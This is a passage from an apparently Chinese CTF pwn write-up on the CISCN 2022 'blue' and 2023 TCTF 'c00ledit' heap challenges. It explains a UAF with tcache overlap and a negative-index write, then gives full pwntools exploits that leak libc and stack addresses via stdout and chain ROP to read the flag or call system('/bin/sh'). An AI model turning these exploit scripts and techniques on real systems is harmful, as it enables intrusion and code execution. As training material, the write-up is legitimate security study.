# sla(b'Please enter how many bits you want to read\n',b'-1')
# pal=b'a'*0x28 + rop.chain()

# sa('Please enter what you want to read:\n',pal)
# sleep(1)

# s(b'/flag\x00')
```

第二种我是第一次见这种用法，非常简便，学到了，要求libc.address为libc_base不然会报错

# [CISCN 2022 华东北]blue

这题着实是让我受益很多（也恶心到了我

ORW

### 漏洞点

首先题目是都是tcache块，最大只能申请0x90(0xa0)的堆块，有一次的uaf，一次的show，和add，delete的功能

### 利用思路

首先是通过申请9个0x80的堆块，然后填满tcache，之后给一个uaf就能到unsortedbin里，然后show就泄露了libc基址，之后要打ORW的一个思路便是申请到栈上，而这就少不了泄露栈地址和一个任意地址写，所以首先回到上面，add了9个堆块，再申请一个隔离块，之后uaf掉第九个堆块，delete掉第八个堆块，就能将unsortedbin和tcachebin实现overlapping，然后再申请一个0x70的堆块，再申请一个0x80的堆块，同时将这个0x80放到tcache中，就能将uaf的第8个堆块和这个0x80堆块overlapping，之后便是通过stdout来泄露environ，然后打到add上ret打orw

### exp

```python
from pwn import *
from ctypes import *
context(os='linux' , arch='amd64' , log_level='debug')

libc=ELF('./libc.so.6')
path='./pwn'
elf=ELF(path)

amd64shell=b"RRYh00AAX1A0hA004X1A4hA00AX1A8QX44Pj0X40PZPjAX4znoNDnRYZnCXAA"

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(content)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda s,n 				:print("\033[31m["+s+" -> "+str(hex(n))+"]\033[0m")

local=0

def run():
    if local:
        return process(path)
    return remote('node4.anna.nssctf.cn',28282)

def debug(duan=None):
    if local:
        if duan:
            gdb.attach(p, execute=duan)
        else:
            gdb.attach(p)
        pause()

p=run()

def choice(num=int):
    sla(b'Choice: ',tbs(num))

menu = 'Choice: '

def add(size, content):
    sla(menu, '1')
    sla('Please input size: ', str(size))
    sa('Please input content: ', content)

def delete(index):
    sla(menu, '2')
    sla('Please input idx: ', str(index))

def show(index):
    sla(menu, '3')
    sla('Please input idx: \n', str(index))

def uaf(idx=int):   #just one
    choice(666)
    sla(b'Please input idx: \n',tbs(idx))

pal=b'a'*0x20

for i in range(9):
    add(0x80,pal)
add(0x80,pal)  #9隔离块

for i in range(7):
    delete(i)

uaf(8)   #8
show(8)

libc_base=u64(r(6).ljust(8,b'\x00'))-2018272
leak("libc_base",libc_base)
stdout = libc_base + libc.sym['_IO_2_1_stdout_']
leak('stdout',stdout)
environ = libc_base + libc.sym['environ']
leak('environ',environ)

delete(7)
add(0x80,pal)  #0 腾一个tcache bin
delete(8)         #放入tcache bin
# debug()

add(0x70,b's1nec-1o')   #1
# debug()
pal=p64(0)+p64(0x91)+p64(stdout)
add(0x70,pal)   #2
add(0x80,b's1nec-1o')   #3
# debug()
pal2 = p64(0xfbad1800) + p64(0) * 3 + p64(environ) + p64(environ + 8) * 2  #fbad1800恰好使check通过
add(0x80,pal2)   #4
stack_addr=u64(ru('\x7f')[-6:].ljust(8,b'\x00'))-0x128  #add的ret-8
leak("stack_addr",stack_addr)
print(stack_addr)
# debug()
delete(3)
delete(2)
# debug()
p3 = p64(0) + p64(0x91) + p64(stack_addr)
add(0x70, p3)#2
add(0x80, 'dddd') #3

read_addr = libc_base + libc.sym['read']
open_addr = libc_base + libc.sym['open']
write_addr = libc_base + libc.sym['write']
#pop_rdi_ret = libc_base + libc.search(asm('pop rdi;ret;')).__next__()
pop_rdi_ret = libc_base + 0x0000000000023b6a
#pop_rsi_ret = libc_base + libc.search(asm('pop rsi;ret;')).__next__()
pop_rsi_ret = libc_base +0x000000000002601f
#pop_rdx_ret = libc_base + libc.search(asm('pop rdx;ret;')).__next__()
pop_rdx_ret = 0x0000000000142c92 + libc_base

flag_addr = stack_addr
ppp = stack_addr + 0x200

p4 = b'./flag\x00\x00'
# open('./flag', 0)
p4 += p64(pop_rdi_ret) + p64(flag_addr) + p64(pop_rsi_ret) + p64(0) + p64(open_addr)
# read(3, ppp, 0x50)
p4 += p64(pop_rdi_ret) + p64(3) + p64(pop_rsi_ret) + p64(ppp) + p64(pop_rdx_ret) + p64(0x50) + p64(read_addr)
# puts(ppp)
puts_addr = libc_base + libc.sym['puts']
p4 += p64(pop_rdi_ret) + p64(ppp) + p64(puts_addr)
add(0x80,p4)

irt()
```

不过有个恶心的点，不知道为什么如果我的

```python
def add(size, content):
    sla(menu, '1')
    sla('Please input size: ', str(size))
    sa('Please input content: ', content)

def delete(index):
    sla(menu, '2')
    sla('Please input idx: ', str(index))

def show(index):
    sla(menu, '3')
    sla('Please input idx: \n', str(index))
```

这部分如果将str改为str().encode会导致之后的puts无法正常输出，挺奇怪的。。。。。

# 2023tctf-c00ledit

本题主要是负数溢出

### 静态分析

```c
__int64 __fastcall main(const char *a1, char **a2, char **a3)
{
  __int64 v3; // rdx
  int v4; // ecx
  __int64 result; // rax

  while ( 2 )
  {
    menu();
    switch ( similar_read() )
    {
      case 1LL:
        add((__int64)a1, (__int64)a2, v3, v4);
        continue;
      case 2LL:
      case 4LL:
        a1 = "Not implemented!";
        puts("Not implemented!");
        continue;
      case 3LL:
        ((void (__fastcall *)(const char *, char **))edit)(a1, a2);
        continue;
      case 5LL:
        result = 0LL;
        break;
      default:
        puts("invalid choice");
        result = 0xFFFFFFFFLL;
        break;
    }
    break;
  }
  return result;
}
```

程序只提供了两个功能，一个add和一个edit，add主要malloc一个0x10，前0x8存大小，后0x8存下一个malloc(0x1000)的地址，而主要的漏洞点在edit

```c
int edit()
{
  const char *v0; // rdi
  __int64 v1; // rbp
  __int64 v2; // rbx
  int result; // eax

  v0 = "No chance!";
  if ( num > 16 )
    return puts(v0);
  __printf_chk(1LL, "Index: ");
  v0 = "Invalid index!";
  v1 = similar_read();
  if ( !heap_addr[v1] )
    return puts(v0);
  __printf_chk(1LL, "Offset: ");
  v2 = similar_read();
  if ( v2 + 7 >= *(_QWORD *)heap_addr[v1] )
  {
    v0 = "Invalid offset!";
    return puts(v0);
  }
  __printf_chk(1LL, "Content: ");
  result = read(0, (void *)(*(_QWORD *)(heap_addr[v1] + 8LL) + v2), 8uLL);// 有一个往上的溢出
  ++num;
  return result;
}
```

发现两个涉及数组的地方均有负数溢出，第一个heap的负数可以涉到

![image-20240618171820924](./images/13.webp)

stdout，因此可以考虑通过stdout来泄露libc基址，会发现在

![image-20240618171953942](./images/14.webp)

在IO_FILE中如果不修改他的三个write指针指向的都是本结构体的高位地址，因此可以覆写低位来泄露结构体的地址，而偏移固然是不变的，就可以泄露libc基址了，然后再泄露environ来打stack rop

```python
from pwn import *
from ctypes import *
context(os='linux' , arch='amd64' , log_level='debug')

libc=ELF('./libc.so.6')
path='./chall'
elf=ELF(path)

amd64shell=b"RRYh00AAX1A0hA004X1A4hA00AX1A8QX44Pj0X40PZPjAX4znoNDnRYZnCXAA"

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(content)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda s,n 				:print("\033[31m["+s+" -> "+str(hex(n))+"]\033[0m")

local=1

def run():
    if local:
        return process(path)
    return remote('node4.anna.nssctf.cn',28282)

def debug(duan=None):
    if local:
        if duan:
            gdb.attach(p, execute=duan)
        else:
            gdb.attach(p)
        pause()

p=run()

def add():
    sla(b'Your choice: ',b'1')

def edit(index,offset,content):
    sla(b'Your choice: ',b'3')
    sla(b'Index: ',str(index))
    sla(b'Offset: ',str(offset))
    sa(b'Content: ',content)

edit(-8,-131,p64(0Xfbad1800))
edit(-8,-91,b'\x30')
libc.address=u64((ru(b'\x7f')[-6:]).ljust(8,b'\x00'))-2210416
leak("libc_base",libc.address)
edit(-8,-91,p64(libc.sym['_environ']+8))
# debug()
for i in range(6):
	p.recv()

#p.recv(0x9f0+13)
p.recv(0xa03)
stack=u64((ru(b'\x7f')[-6:]).ljust(8,b'\x00'))
leak('stack',stack)
main_ret=stack-0x120
add()
edit(0,-24,p64(main_ret))
edit(0,8,p64(next(libc.search(b'/bin/sh'))))
edit(0,24,p64(libc.sym['system']))
edit(0,16,p64(libc.search(asm('pop rdi;ret;')).__next__()+1))
edit(0,0,p64(libc.search(asm('pop rdi;ret;')).__next__()))

# debug()
irt()
```

注意栈平衡，听说也可以打修改got.plt来shellcode，不过感觉是要再写
